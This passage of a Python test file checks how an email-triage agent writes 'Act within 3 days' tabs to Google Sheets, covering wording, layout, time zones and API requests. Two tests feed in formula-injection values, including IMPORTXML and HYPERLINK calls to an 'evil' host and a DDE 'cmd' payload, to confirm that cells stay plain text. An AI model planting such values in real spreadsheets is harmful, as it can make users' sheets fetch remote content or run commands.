    thread = [row("a", 17, "Landlord <ll@x.example>"), row("b", 18, '"Riya Shah" <riya@x.example>'),
              row("c", 19, "Her Name <her@firm.com>")]
    assert _one(*thread).counterpart == "Riya Shah"
    assert _one(row("only", 19, "Her Name <her@firm.com>")).counterpart == "", "nobody else wrote"


@pytest.mark.parametrize("due,waiting,words", [
    (-1, 3, "Overdue 1 day"), (-6, 3, "Overdue 6 days"), (-14, 3, "Overdue 14 days"),
    (0, 3, "Today"), (1, 3, "Tomorrow"), (2, 3, "In 2 days"), (3, 3, "In 3 days"),
    (None, 0, "Came in today"), (None, 1, "Waiting 1 day"), (None, 5, "Waiting 5 days"),
])
def test_when_says_it_in_words(due, waiting, words):
    assert ft.act_when(_proc(due=due, waiting=waiting), FT_NOW) == words


def test_the_due_date_is_written_out_with_the_year_only_when_it_is_another_year():
    assert ft.due_text(date(2026, 12, 9), FT_TODAY) == "Wed 9 Dec"
    assert ft.due_text(date(2027, 1, 1), FT_TODAY) == "Fri 1 Jan 2027"
    assert ft.due_text(None, FT_TODAY) == ""


def _view(n: int, *, overdue: int = 0, slipped: int = 0) -> wt.Focus:
    processes = [_proc(f"d{i}", due=-1 - i) for i in range(overdue)]
    processes += [_proc(f"u{i:03d}", waiting=i % 5) for i in range(n - overdue)]
    processes += [_proc(f"s{i}", waiting=20) for i in range(slipped)]
    return wt.act_view(processes, local=FT_NOW)


@pytest.mark.parametrize("n,overdue,reading,story", [
    (0, 0, False, "Nothing to act on in the next 3 days."),
    (0, 0, True, "Nothing to act on yet."),
    (1, 0, False, "1 conversation to act on within 3 days."),
    (2, 1, False, "2 conversations to act on within 3 days. 1 is overdue."),
    (142, 3, False, "142 conversations to act on within 3 days. 3 are overdue. Showing the first 100."),
])
def test_row_one_tells_the_story_with_the_true_counts(n, overdue, reading, story):
    grid = ft.content(ft.ACT, _view(n, overdue=overdue), local=FT_NOW, reading=reading)
    assert grid[0] == [story, "", "", "", "", "", ""], "B1:G1 stay empty so A1 can overflow"


def test_counts_carry_thousands_separators():
    view = wt.Focus(shown=[_proc()], total=1142, overdue=0, slipped=0)
    assert ft.content(ft.ACT, view, local=FT_NOW, reading=False)[0][0].startswith("1,142 conversations")


def test_row_two_says_how_a_row_leaves_and_when_the_list_is_not_final():
    full, empty = _view(3), _view(0)
    assert ft.content(ft.ACT, full, local=FT_NOW, reading=False)[1][0] == sl.FOCUS_ACT_HOW
    assert ft.content(ft.ACT, full, local=FT_NOW, reading=True)[1][0] == sl.FOCUS_ACT_HOW_READING
    assert ft.content(ft.ACT, empty, local=FT_NOW, reading=False)[1][0] == sl.FOCUS_ACT_HOW_EMPTY
    assert ft.content(ft.ACT, empty, local=FT_NOW, reading=True)[1][0] == sl.FOCUS_ACT_HOW_EMPTY_READING
    assert "Done or Ignore on the Inbox tab" in sl.FOCUS_ACT_HOW


def test_the_tab_is_header_then_one_row_a_conversation_then_a_blank_row_and_the_footer():
    late = _proc("late", due=-2, title="=HYPERLINK(\"http://evil\",\"x\")", sender="Riya Shah")
    silent = _proc("date-only", due=1, action="")
    grid = ft.content(ft.ACT, wt.act_view([late, silent], local=FT_NOW), local=FT_NOW, reading=False)
    assert grid[2] == list(sl.FOCUS_HEADERS) == [
        "When", "Next action", "Conversation", "From", "Kind", "Due date", "Link"]
    assert grid[3] == ["Overdue 2 days", "Send the shortlist.", "=HYPERLINK(\"http://evil\",\"x\")",
                       "Riya Shah", "Reply needed", "Sun 6 Dec", sl.message_link("m-late")]
    assert grid[4][:2] == ["Tomorrow", "Open the email to see what is needed."], "asks through its date only"
    assert grid[5] == [""] * 7, "one blank row"
    assert grid[6] == ["Rows older than 14 days drop off this list. The emails stay on your Inbox tab."] + [""] * 6
    assert len(grid) == 7


def test_an_empty_tab_has_no_rows_and_no_footer_and_a_full_one_says_how_many_are_not_shown():
    assert len(ft.content(ft.ACT, _view(0), local=FT_NOW, reading=False)) == 3
    grid = ft.content(ft.ACT, _view(142, slipped=4), local=FT_NOW, reading=False)
    assert len(grid) == 3 + 100 + 1 + 2 == ft.LAST_ROW
    assert grid[-2][0] == "42 more are not shown. They move up as you clear the rows above."
    assert grid[-1][0].startswith("Rows older than 14 days")
    assert "Worktree" not in "".join(cell for row in grid for cell in row), \
        "a row the cap cut is not promised to be on a tab that may not hold it"


def _rect(requests: list[dict]) -> dict:
    """The one ``updateCells`` of a content write (her filter is cleared ahead of it)."""
    (update,) = [r["updateCells"] for r in requests if "updateCells" in r]
    return update


def _cells_of(requests: list[dict]) -> list[list[dict]]:
    return [row["values"] for row in _rect(requests)["rows"]]


def test_the_whole_rectangle_is_written_as_text_with_the_link_as_a_run_and_never_a_formula():
    late = _proc("late", due=-2, title="=IMPORTXML(\"http://evil\")", action="+cmd|' /C calc'!A0")
    grid = ft.content(ft.ACT, wt.act_view([late], local=FT_NOW), local=FT_NOW, reading=False)
    requests = ft.content_requests(77, grid, stamp="Updated Tue 8 Dec at 3:40 pm (GMT+5:30)")
    assert [next(iter(r)) for r in requests] == ["clearBasicFilter", "updateCells"]
    assert requests[0] == {"clearBasicFilter": {"sheetId": 77}}, \
        "a filter of hers would hide today's rows by yesterday's row numbers"
    sw._views_only(requests, {77})
    update = _rect(requests)
    assert update["start"] == {"sheetId": 77, "rowIndex": 0, "columnIndex": 0}, "by sheet id, from A1"
    assert update["fields"] == "userEnteredValue,textFormatRuns,userEnteredFormat.textFormat.link"
    cells = _cells_of(requests)
    assert len(cells) == ft.LAST_ROW and all(len(row) == 7 for row in cells), "the whole rectangle, every time"
    for row in cells:
        for cell in row:
            assert set(cell.get("userEnteredValue") or {}) <= {"stringValue"}
    sw._raw_only(requests)
    assert cells[0][6] == {"userEnteredValue": {"stringValue": "Updated Tue 8 Dec at 3:40 pm (GMT+5:30)"}}
    assert cells[3][2]["userEnteredValue"]["stringValue"] == "=IMPORTXML(\"http://evil\")"
    link = cells[3][6]
    assert link["userEnteredValue"] == {"stringValue": "Open email"}
    assert link["textFormatRuns"][0]["format"]["link"]["uri"] == sl.message_link("m-late")
    assert cells[4] == [{}] * 7 and cells[-1] == [{}] * 7, "what a longer build left is blanked"
    assert cells[5][6] == {}, "a footer line carries no link"


def test_the_content_hash_is_the_rows_and_their_order_and_not_the_stamp():
    a, b = _proc("a", waiting=1), _proc("b", waiting=2)
    one = ft.content(ft.ACT, wt.act_view([a, b], local=FT_NOW), local=FT_NOW, reading=False)
    assert ft.content_hash(one) == ft.content_hash([list(row) for row in one])
    moved = [one[0], one[1], one[2], one[4], one[3], *one[5:]]
    assert ft.content_hash(moved) != ft.content_hash(one)
    later = FT_NOW + timedelta(hours=3)
    same_day = ft.content(ft.ACT, wt.act_view([a, b], local=later), local=later, reading=False)
    assert ft.content_hash(same_day) == ft.content_hash(one), "the passing of an afternoon changes nothing"
    assert _rect(ft.content_requests(5, one, stamp="Updated one"))["rows"][1:] == \
        _rect(ft.content_requests(5, one, stamp="Updated two"))["rows"][1:], "the stamp is one cell"
    dated = [_proc("d", due=1)]
    assert ft.content_hash(ft.content(ft.ACT, wt.act_view(dated, local=FT_NOW), local=FT_NOW, reading=False)) \
        != ft.content_hash(ft.content(ft.ACT, wt.act_view(dated, local=FT_NOW + timedelta(days=1)),
                                      local=FT_NOW + timedelta(days=1), reading=False)), \
        "Tomorrow becomes Today at midnight, and that is a rewrite"


@pytest.mark.parametrize("zone,hour,minute,words", [
    ("Asia/Kolkata", 10, 10, "Tue 8 Dec at 3:40 pm (GMT+5:30)"),
    ("Asia/Manila", 16, 5, "Wed 9 Dec at 12:05 am (GMT+8)"),
    ("America/Los_Angeles", 20, 0, "Tue 8 Dec at 12:00 pm (GMT-8)"),
    ("Etc/UTC", 0, 7, "Tue 8 Dec at 12:07 am (GMT+0)"),
])
def test_the_stamp_names_the_day_the_time_and_the_offset_never_a_zone_abbreviation(zone, hour, minute, words):
    from datetime import timezone
    from zoneinfo import ZoneInfo

    local = datetime(2026, 12, 8, hour, minute, tzinfo=timezone.utc).astimezone(ZoneInfo(zone))
    assert ft.stamp_text(local) == "Updated " + words
    assert ft.stale_text(local) == f"Not updated since {words}. The agent is retrying."
    assert ft.stale_text(local).startswith(sl.FOCUS_STALE_PREFIX)



def test_on_a_midnight_sheet_the_stamp_is_signed_and_only_the_stale_one_turns_the_band_cream():
    """S7 3.8, 3.9 and 5.4: "Updated by Inbox Triage on ..." and "Not updated
    since ... Inbox Triage is retrying.". The band's rule reads the stamp's
    first letter with a one-argument LEFT — no separator for a ";" locale to
    refuse — and of everything the stamp cell holds only the stale words
    begin with "N"."""
    from datetime import timezone
    from zoneinfo import ZoneInfo

    local = datetime(2026, 12, 8, 15, 46, tzinfo=timezone.utc).astimezone(ZoneInfo("Asia/Kolkata"))
    words = "Tue 8 Dec at 9:16 pm (GMT+5:30)"
    assert ft.stamp_text(local, midnight=True) == "Updated by Inbox Triage on " + words
    assert ft.stale_text(local, midnight=True) == f"Not updated since {words}. Inbox Triage is retrying."
    assert ft.stamp_text(local) == "Updated " + words, "classic keeps its words"
    assert ft.STALE_BAND_FORMULA == '=LEFT($G$1)="N"'
    held = [ft.stamp_text(local, midnight=True), ft.stamp_text(local), wk.paused_text(local), wk.paused_text(None), ""]
    assert not [text for text in held if text[:1] == "N"]
    assert ft.stale_text(local, midnight=True)[:1] == ft.stale_text(local)[:1] == "N"
    band = [r["addConditionalFormatRule"]["rule"] for r in ft.rule_requests(712200, midnight=True)][-1]
    assert band["ranges"] == [{"sheetId": 712200, "startRowIndex": 0, "endRowIndex": 1,
                               "startColumnIndex": 0, "endColumnIndex": 7}], "the whole band, A1:G1"
    assert band["booleanRule"]["condition"] == {
        "type": "CUSTOM_FORMULA", "values": [{"userEnteredValue": '=LEFT($G$1)="N"'}]}
    assert band["booleanRule"]["format"] == {
        "backgroundColor": style.rgb("#FFF0C7"), "textFormat": {"foregroundColor": style.rgb("#7A4900"), "bold": True}}
    assert ft.rule_signature(band) in ft.agent_rule_signatures(712200), "the agent's, so a restyle can replace it"
    stamp_rule = ft.rule_requests(712200)[-1]["addConditionalFormatRule"]["rule"]
    assert ft.rule_signature(stamp_rule) in ft.agent_rule_signatures(712200), \
        "released Midnight's stamp rule (the classic one's condition and range) is still recognised"


def _merged_format(requests: list[dict], sheet_id: int, row: int, col: int) -> dict:
    """The cell format the ``repeatCell`` requests give one cell, in order."""
    out: dict = {}
    for request in requests:
        cell = request.get("repeatCell")
        if not cell:
            continue
        rng = cell["range"]
        if rng["sheetId"] != sheet_id or not (
            rng.get("startRowIndex", 0) <= row < rng.get("endRowIndex", 10 ** 6)
            and rng.get("startColumnIndex", 0) <= col < rng.get("endColumnIndex", 10 ** 6)
        ):
            continue
        fmt = cell["cell"]["userEnteredFormat"]
        for key, value in fmt.items():
            out[key] = {**out.get(key, {}), **value} if key == "textFormat" else value
    return out


def test_a_midnight_page_tab_is_made_in_s7s_anatomy_band_stamp_light_heads_and_quiet_kind_and_due():
    """S7 3.1, 3.3, 3.5 and 4.3 (``act_after.png``): row 1 the dark band —
    the story 12 pt bold white, the stamp 9 pt slate right-aligned with 8 px
    on its right — 36 px; row 2 the how-to line 9 pt muted, 24 px; row 3
    the light heads (band tint, 10 pt bold ink, centred, clipped), 28 px.
    "When", Kind and Due date muted. Act blue, Long-term slate; classic
    unchanged."""
    sid = 712200
    requests = ft.creation_requests(_focus_meta(), ft.ACT, sheet_id=sid, index=1, midnight=True)
    rows = [r["updateDimensionProperties"] for r in requests if "updateDimensionProperties" in r
            and r["updateDimensionProperties"]["range"]["dimension"] == "ROWS"]
    assert [(h["range"]["startIndex"], h["properties"]["pixelSize"]) for h in rows] == [(0, 36), (1, 24), (2, 28)]
    band, white, slate = style.rgb("#0F1A30"), style.rgb("#FFFFFF"), style.rgb("#B9C5DB")
    for col in range(7):
        cell = _merged_format(requests, sid, 0, col)
        assert cell["backgroundColor"] == band and cell["verticalAlignment"] == "MIDDLE", col
        assert cell["wrapStrategy"] == "OVERFLOW_CELL", "the story and the stamp spill into the empty band"
    a1, g1 = _merged_format(requests, sid, 0, 0), _merged_format(requests, sid, 0, 6)
    assert a1["textFormat"] == {"foregroundColor": white, "bold": True, "fontSize": 12}
    assert g1["textFormat"] == {"foregroundColor": slate, "bold": False, "fontSize": 9}
    assert g1["horizontalAlignment"] == "RIGHT" and g1["padding"]["right"] == 8
    how = _merged_format(requests, sid, 1, 0)
    assert "backgroundColor" not in how
    assert how["textFormat"] == {"foregroundColor": style.rgb(style.MUTED_TEXT), "bold": False, "fontSize": 9}
    for col in range(7):
        head = _merged_format(requests, sid, 2, col)
        assert head["backgroundColor"] == style.rgb("#F2F5FA") and head["wrapStrategy"] == "CLIP", col
        assert head["textFormat"] == {"foregroundColor": style.rgb(style.BODY_TEXT), "bold": True, "fontSize": 10}
        assert head["verticalAlignment"] == "MIDDLE"
    muted = style.rgb(style.MUTED_TEXT)
    body = [_merged_format(requests, sid, 3, col)["textFormat"]["foregroundColor"] == muted for col in range(7)]
    assert body == [True, False, False, False, True, True, False], "When, Kind and Due date quiet"
    props = next(r["addSheet"]["properties"] for r in requests if "addSheet" in r)
    assert props["tabColorStyle"] == {"rgbColor": style.rgb(style.BRAND_BLUE)}, "Act: start here"
    long = next(r["addSheet"]["properties"] for r in ft.creation_requests(
        _focus_meta(), ft.LONG, sheet_id=712300, index=2, midnight=True) if "addSheet" in r)
    assert long["tabColorStyle"] == {"rgbColor": slate}, "Long-term: the agent writes it"
    assert ft.tab_color(ft.LONG) is None and ft.tab_color(ft.ACT) == style.BRAND_BLUE, "classic: Act alone"
    assert sl.FOCUS_MIDNIGHT_HEAD_PIXELS == (36, 24, 28) and sl.FOCUS_MIDNIGHT_1_HEAD_PIXELS == (36, 24, 36)


def test_midnight_conversation_rows_carry_chip_gaps_on_when_and_a_hairline_from_the_next_column():
    """S7 3.3 and 4.3: white 3 px edges above and below each "When" chip, so
    chips read apart; the hairline under the rest of the row starts at the
    column after When. Head, blank and footer rows carry no border; classic
    writes none."""
    grid = [ft._line("1 conversation to act on within 3 days."), ft._line("How."), list(sl.FOCUS_HEADERS),
            ["Today", "Send it.", "Invoice", "Ann", "Reply needed", "Tue 8 Dec", "https://mail.google.com/x"],
            ft._line(""), ft._line("1 more is not shown.")]
    (_, write) = ft.content_requests(712200, grid, stamp="s", midnight=True)
    rows = write["updateCells"]["rows"]
    gap = {"style": "SOLID_THICK", "colorStyle": {"rgbColor": style.rgb("#FFFFFF")}}
    assert rows[3]["values"][0]["userEnteredFormat"]["borders"] == {"top": gap, "bottom": gap}
    assert [v["userEnteredFormat"]["borders"] for v in rows[3]["values"][1:]] == [{"bottom": style.rule_line()}] * 6
    assert not [v for r in rows[:3] + rows[4:] for v in r["values"] if "borders" in (v.get("userEnteredFormat") or {})]
    assert "borders" not in repr(ft.content_requests(712200, grid, stamp="s"))


def _focus_meta(*entries: tuple[str, str]) -> dict:
    return {"developerMetadata": [
        {"metadataId": 40 + i, "metadataKey": key, "metadataValue": value}
        for i, (key, value) in enumerate(entries)
    ]}


def test_whose_tab_it_is_is_decided_by_the_marker_then_the_title():
    key = ft.ACT.marker_key
    assert key == "agentos.a12.focus.act"
    tabs = {"Inbox": 1, "Her name for it": 712200}
    assert ft.standing(_focus_meta((key, "712200")), tabs, ft.ACT) == (ft.OURS, 712200), "a rename is followed"
    assert ft.standing(_focus_meta((key, "712200")), {"Inbox": 1}, ft.ACT) == (ft.DELETED, None), \
        "the marker without its tab: she deleted it, and it is never made again"
    assert ft.standing(_focus_meta((key, "712200")), {"Inbox": 1, "Act within 3 days": 9}, ft.ACT) == \
        (ft.DELETED, None), "a tab she made in its place is hers"
    for hers in ("Act within 3 days", "act within 3 DAYS"):
        assert ft.standing(_focus_meta(), {"Inbox": 1, hers: 9}, ft.ACT) == (ft.CLAIMED, None)
    assert ft.standing(_focus_meta((dash.MARKER_KEY, "9")), {"Inbox": 1, "Dashboard": 9}, ft.ACT) == (ft.ABSENT, None)
    assert ft.standing(_focus_meta((key, "not a number")), {"Inbox": 1}, ft.ACT) == (ft.ABSENT, None)


def test_the_four_built_in_tab_names_are_reserved_and_no_focus_tab_takes_one():
    assert ft.RESERVED_TITLES == ("Inbox", "Upcoming", "Worktree", "Dashboard")
    assert all(ft.is_reserved(name) for name in ("inbox", "UPCOMING", "Worktree", " Dashboard "))
    assert not any(ft.is_reserved(tab.title) for tab in ft.TABS)
    assert len({tab.key for tab in ft.TABS}) == len({tab.title.casefold() for tab in ft.TABS}) == len(ft.TABS)


def test_a_focus_tab_is_created_whole_in_one_batch_with_the_marker_last_and_no_formula():
    stale = _focus_meta((ft.ACT.marker_key, "junk"), (sl.WORKTREE_MARKER_KEY, "3"))
    requests = ft.creation_requests(stale, ft.ACT, sheet_id=712200, index=1)
    names = [next(iter(r)) for r in requests]
    assert names[0] == "deleteDeveloperMetadata" and names[1] == "addSheet"
    assert names.count("deleteDeveloperMetadata") == 1, "only its own stale marker, never another tab's"
    assert names[-1] == "createDeveloperMetadata" and names.count("createDeveloperMetadata") == 1
    marker = requests[-1]["createDeveloperMetadata"]["developerMetadata"]
    assert (marker["metadataKey"], marker["metadataValue"]) == ("agentos.a12.focus.act", "712200")
    assert marker["location"] == {"spreadsheet": True}

    props = requests[1]["addSheet"]["properties"]
    assert (props["sheetId"], props["title"], props["index"]) == (712200, "Act within 3 days", 1)
    assert props["gridProperties"] == {"rowCount": 110, "columnCount": 7, "frozenRowCount": 3}
    assert props["tabColorStyle"] == {"rgbColor": style.rgb(style.BRAND_BLUE)}
    assert ft.LAST_ROW <= sl.FOCUS_GRID_ROWS, "the fullest tab fits the grid it is given"

    widths = [r["updateDimensionProperties"] for r in requests if "updateDimensionProperties" in r
              and r["updateDimensionProperties"]["range"]["dimension"] == "COLUMNS"]
    assert [w["properties"]["pixelSize"] for w in widths] == [125, 340, 250, 150, 125, 110, 90]
    (protected,) = [r["addProtectedRange"]["protectedRange"] for r in requests if "addProtectedRange" in r]
    assert protected == {"range": {"sheetId": 712200}, "warningOnly": True,
                         "description": sl.FOCUS_PROTECTION_NOTE}, "a warning, never a lock"

    cells = _cells_of([r for r in requests if "updateCells" in r])
    assert cells[0][0] == {"userEnteredValue": {"stringValue": "Getting your list ready."}}
    assert cells[1][0]["userEnteredValue"]["stringValue"].startswith("This fills in within a few minutes")
    assert [c["userEnteredValue"]["stringValue"] for c in cells[2]] == list(sl.FOCUS_HEADERS)
    assert cells[0][6] == {}, "no stamp before the first build"
    sw._raw_only(requests)
    assert "formulaValue" not in repr(requests) and "CUSTOM_FORMULA" not in repr(requests), \
        "nothing a ';' locale could refuse"
    assert all(r[next(iter(r))].get("range", {}).get("sheetId", 712200) == 712200
               for r in requests if next(iter(r)) in ("repeatCell", "updateDimensionProperties"))


def test_the_when_colours_are_text_rules_that_match_the_words_the_tab_writes():
    requests = ft.creation_requests({}, ft.ACT, sheet_id=5, index=0)
    rules = [r["addConditionalFormatRule"] for r in requests if "addConditionalFormatRule" in r]
    assert [rule["index"] for rule in rules] == list(range(len(rules)))
    seen = {}
    for rule in rules:
        (rng,) = rule["rule"]["ranges"]
        condition = rule["rule"]["booleanRule"]["condition"]
        seen[(condition["type"], condition["values"][0]["userEnteredValue"])] = (
            rng, rule["rule"]["booleanRule"]["format"])
    when = {"sheetId": 5, "startRowIndex": 3, "startColumnIndex": 0, "endColumnIndex": 1}
    red, _ = style.Classic.DUE_OVERDUE_FILL, style.Classic.DUE_OVERDUE_TEXT
    assert seen[("TEXT_STARTS_WITH", "Overdue")] == (when, style._cell_format(red, style.Classic.DUE_OVERDUE_TEXT, bold=True))
    for word in ("Today", "Tomorrow"):
        assert seen[("TEXT_EQ", word)] == (when, style._cell_format(style.Classic.DUE_SOON_FILL, style.Classic.DUE_SOON_TEXT, bold=True))
    assert seen[("TEXT_STARTS_WITH", "In ")] == (when, style._cell_format(style.Classic.DUE_LATER_FILL, style.Classic.DUE_LATER_TEXT))
    stamp = {"sheetId": 5, "startRowIndex": 0, "endRowIndex": 1, "startColumnIndex": 6, "endColumnIndex": 7}
    assert seen[("TEXT_STARTS_WITH", "Not updated")] == (stamp, style._cell_format(None, style.Classic.DEADLINE_SOON_TEXT, bold=True))
    assert len(seen) == 5
    for due, words in ((-3, "Overdue"), (2, "In ")):
        assert ft.act_when(_proc(due=due), FT_NOW).startswith(words)
    assert not ft.act_when(_proc(due=None, waiting=4), FT_NOW).startswith(("Overdue", "In ")), \
        "an undated wait is never coloured, however long"


def test_a_grid_she_shrank_is_grown_back_and_a_whole_one_is_left_alone():
    assert ft.grid_repair_requests(5, rows=110, columns=7) == []
    assert ft.grid_repair_requests(5, rows=None, columns=None) == [], "not told: nothing is guessed"
    assert ft.grid_repair_requests(5, rows=40, columns=5) == [
        {"appendDimension": {"sheetId": 5, "dimension": "ROWS", "length": 70}},
        {"appendDimension": {"sheetId": 5, "dimension": "COLUMNS", "length": 2}},
    ]


def test_the_worktree_body_can_ride_in_a_batch_addressed_by_sheet_id():
    rows = [["a"] * len(sl.WORKTREE_HEADERS), ["=b", "", "c"]]
    (request,) = sl.worktree_requests(31, rows, previous_rows=4)
    update = request["updateCells"]
    assert update["start"] == {"sheetId": 31, "rowIndex": 1, "columnIndex": 0}, "row 2 down: the header is set-up's"
    assert update["fields"] == "userEnteredValue"
    cells = [row["values"] for row in update["rows"]]
    assert len(cells) == 4 and all(len(row) == len(sl.WORKTREE_HEADERS) for row in cells)
    assert cells[1][0] == {"userEnteredValue": {"stringValue": "=b"}} and cells[1][1] == {}
    assert cells[2] == cells[3] == [{}] * len(sl.WORKTREE_HEADERS), "a longer build's leftovers are blanked"
    assert sl.worktree_requests(31, [], previous_rows=0) == []


def test_the_panel_sentences_name_the_tab():
    assert ft.note_for(ft.ACT, ft.CLAIMED) == (
        'Your sheet already has a tab named "Act within 3 days", so the agent did not add its own. '
        "Rename yours and the agent adds its tab within the hour.")
    assert ft.note_for(ft.ACT, ft.DELETED) == (
        'You deleted the "Act within 3 days" tab, so the agent stopped updating it.')
    assert ft.note_for(ft.ACT, ft.OURS) == ""
    assert ft.note_for(ft.ACT, ft.OURS, error="Sheets views write was refused: HTTP 400",
                       written="Tue 8 Dec at 1:10 pm (GMT+5:30)") == (
        'The agent could not update your "Act within 3 days" tab. It shows what was true on '
        "Tue 8 Dec at 1:10 pm (GMT+5:30). Sheets views write was refused: HTTP 400")


# --------------------------------------------------------------------------- #
# Tester's adversarial pass, 2026-12-08 (S1, before the switch is turned on).
# Tests named RED fail on purpose: each is a defect or a contradiction a user
# would see, with its reproduction. Nothing here was weakened to pass.
# --------------------------------------------------------------------------- #

def _ft_mail(mid, days_ago, *, due=None, action="Send the signed copy.", status="", thread="t1"):
    """One inbound row of a conversation, dated against FT_TODAY."""
    return wt.ThreadMessage(
        message_id=mid, thread_id=thread, subject="Monthly filing", category="action_required",
        received_at=datetime(2026, 12, 8, 10, 0, tzinfo=sl_triage.TEAM_TIMEZONE) - timedelta(days=days_ago),
        action=action, deadline=None if due is None else FT_TODAY + timedelta(days=due),
        from_me=False, user_status=status, sender='"Riya Shah" <riya@acme.example>',
    )


def _ft_reply(mid, days_ago, *, thread="t1"):
    """A sent marker: she replied — a time and a side, nothing else."""
    return wt.ThreadMessage(
        message_id=mid, thread_id=thread, subject="", category="", action=None, deadline=None,
        received_at=datetime(2026, 12, 8, 11, 0, tzinfo=sl_triage.TEAM_TIMEZONE) - timedelta(days=days_ago),
        from_me=True, on_sheet=False,
    )


def _ft_place(*messages):
    tree = wt.build(list(messages), today=FT_TODAY)
    assert len(tree.all_open) == 1, tree.all_open
    process = tree.all_open[0]
    return wt.focus_of(process, local=FT_NOW), process


@pytest.mark.parametrize("header", [
    "riya@acme.example (Riya Shah)",                              # RFC 822 comment form, no brackets
    "Riya Shah (riya@acme.example) <riya@acme.example>",          # Outlook's "name (address)"
    '"Riya Shah [riya@acme.example]" <riya@acme.example>',
    "riya@acme.example via DocuSign <dse@docusign.example>",      # a relay naming whose mail it is
    '"Riya Shah <riya@acme.example>" <relay@lists.example>',      # the address inside the quoted name
    "Riya Shah riya@acme.example",
])
def test_tester_RED_from_never_shows_an_address_whatever_shape_the_header_has(header):
    """``display_name`` promises "a name and never an address" and the From
    column is written from it. It only handles a header that is nothing BUT
    an address; one that carries the address inside its display name comes
    out with it."""
    shown = wt.display_name(header)
    assert shown, "never blank for a header that names someone"
    assert not re.search(r"[^\s<>()\[\]]+@[^\s<>()\[\]]+\.[a-z]{2,}", shown), shown


def test_tester_RED_a_deadline_due_tomorrow_is_on_the_tab_even_when_an_older_one_in_the_thread_was_never_closed():
    """A long conversation: a deadline that passed 20 days ago was never marked
    Done, and yesterday's mail in the same thread sets a new one for tomorrow.
    ``Process.due`` is the EARLIEST open deadline, so the rule sees only the
    old one, calls the whole conversation "slipped", and "Act within 3 days"
    does not list something due tomorrow — while the Dashboard counts that row
    under "Deadlines in the next 7 days: 1 due today or tomorrow" and Today's
    plan may name it."""
    place, process = _ft_place(
        _ft_mail("old", 21, due=-20), _ft_mail("new", 1, due=1, action="File the December return."))
    assert process.due == FT_TODAY - timedelta(days=20), "what the rule is handed"
    assert place == wt.FOCUS_ACT, f"due tomorrow, and placed {place!r}"


def test_tester_RED_marking_the_email_the_row_links_to_done_clears_the_row():
    """Row 2 of the tab: "To clear a row, reply to the email, or set its Status
    to Done or Ignore on the Inbox tab." The plan (section 3): "she marks any
    row of that conversation Done or Ignore". The row links to the LATEST
    email. She marks that email Done — and the conversation stays on the tab,
    now showing the previous email's action, because a conversation closes
    only when EVERY row of it is closed. Any thread with two inbound emails
    that each carry an action does this. Either the rule or the sentence has
    to change (owner's call); as shipped they contradict each other."""
    place, process = _ft_place(
        _ft_mail("first", 3, action="Send the draft."),
        _ft_mail("latest", 1, action="Send the signed copy.", status="Done"))
    assert process.latest_link == sl.message_link("latest"), "the email the row opens"
    assert place != wt.FOCUS_ACT, (
        f"still on the tab after Done on the linked email, now saying {process.next_action!r}")


def test_tester_RED_replying_clears_a_dated_row_or_row_two_does_not_say_it_does():
    """The same sentence promises that a reply clears a row. For an UNDATED
    request it does (the next move becomes theirs). For a dated one the rule
    is "the date alone decides, whoever owes the next move": she replies, the
    row stays, and from the next day it turns red — "Overdue N days" — for
    two weeks. Passes when either the rule or the words change."""
    undated, _ = _ft_place(_ft_mail("ask", 2), _ft_reply("sent", 1))
    assert undated == wt.FOCUS_NONE, "an undated request does leave when she replies"
    dated, process = _ft_place(_ft_mail("ask", 2, due=1), _ft_reply("sent", 1))
    assert process.status == wt.STATUS_WAITING_ON_THEM, "she has replied"
    assert dated != wt.FOCUS_ACT or "reply to the email" not in sl.FOCUS_ACT_HOW


def test_tester_the_sheets_own_midnight_decides_the_words_in_manila_los_angeles_and_across_dst():
    """Green pins for the zone boundaries the brief names."""
    from zoneinfo import ZoneInfo

    due_8th, due_11th, due_12th = (_proc(due=d) for d in (0, 3, 4))
    # 00:30 on the 9th in Manila is 22:00 on the 8th in India.
    manila = datetime(2026, 12, 9, 0, 30, tzinfo=ZoneInfo("Asia/Manila"))
    india = manila.astimezone(sl_triage.TEAM_TIMEZONE)
    assert india.date() == FT_TODAY
    assert (ft.act_when(due_8th, india), ft.act_when(due_8th, manila)) == ("Today", "Overdue 1 day")
    assert wt.focus_of(due_12th, local=india) == wt.FOCUS_NONE and wt.focus_of(due_12th, local=manila) == wt.FOCUS_ACT
    # 23:30 on the 7th in Los Angeles is 13:00 on the 8th in India.
    la = datetime(2026, 12, 7, 23, 30, tzinfo=ZoneInfo("America/Los_Angeles"))
    assert ft.act_when(due_8th, la) == "Tomorrow"
    assert wt.focus_of(due_11th, local=la) == wt.FOCUS_NONE, "four days out on her calendar"
    assert wt.focus_of(due_11th, local=la + timedelta(minutes=30)) == wt.FOCUS_ACT, "her midnight brings it in"
    assert ft.clock_text(la) == "Mon 7 Dec at 11:30 pm (GMT-8)"
    # Exactly 14 and 15 days: the last day on the tab and the first day off it.
    assert [wt.focus_of(_proc(due=d), local=FT_NOW) for d in (-14, -15)] == [wt.FOCUS_ACT, wt.FOCUS_SLIPPED]
    assert [wt.focus_of(_proc(waiting=w), local=FT_NOW) for w in (14, 15)] == [wt.FOCUS_ACT, wt.FOCUS_SLIPPED]
    # The night the clocks go forward in Los Angeles (2027-03-14): a calendar day is still a day.
    asked = wt.Process(
        thread_id="t", title="T", type_label="Reply needed", status=wt.STATUS_WAITING_ON_US,
        next_action="Reply", waiting_days=0, due=None, mails=1, latest_link="",
        latest_at=datetime(2027, 3, 13, 23, 50, tzinfo=ZoneInfo("America/Los_Angeles")),
    )
    after = datetime(2027, 3, 14, 3, 10, tzinfo=ZoneInfo("America/Los_Angeles"))
    assert wt.days_waited(asked, local=after) == 1 and ft.clock_text(after).endswith("(GMT-7)")
    # A Deadline cell she typed as a date reads as no date at all (the Dashboard reads it as one).
    assert wt._deadline("12/9/2026") is None and wt._deadline("9 Dec") is None
    assert wt._deadline("2026-12-09") == date(2026, 12, 9)


# --------------------------------------------------------------------------- #
# Fix pass, 2026-12-08 — the rules settled after the tester's pass
# --------------------------------------------------------------------------- #

def _ft_tab_row(*messages):
    """The conversation's row on the tab, as ``{header: cell}`` (None when it is not on it)."""
    tree = wt.build(list(messages), today=FT_TODAY)
    view = wt.act_view(tree.all_open, local=FT_NOW)
    grid = ft.content(ft.ACT, view, local=FT_NOW, reading=False)
    return dict(zip(sl.FOCUS_HEADERS, grid[3])) if view.shown else None


def test_a_done_row_closes_every_older_row_of_its_conversation_and_newer_mail_reopens_it():
    """Rule 1. She marks an email Done: everything of that conversation up to
    and including it is dealt with. Mail that came after it is open."""
    first = _ft_mail("first", 5, action="Send the draft.", due=1)
    second = _ft_mail("second", 3, action="Send the signed copy.", status="Done")
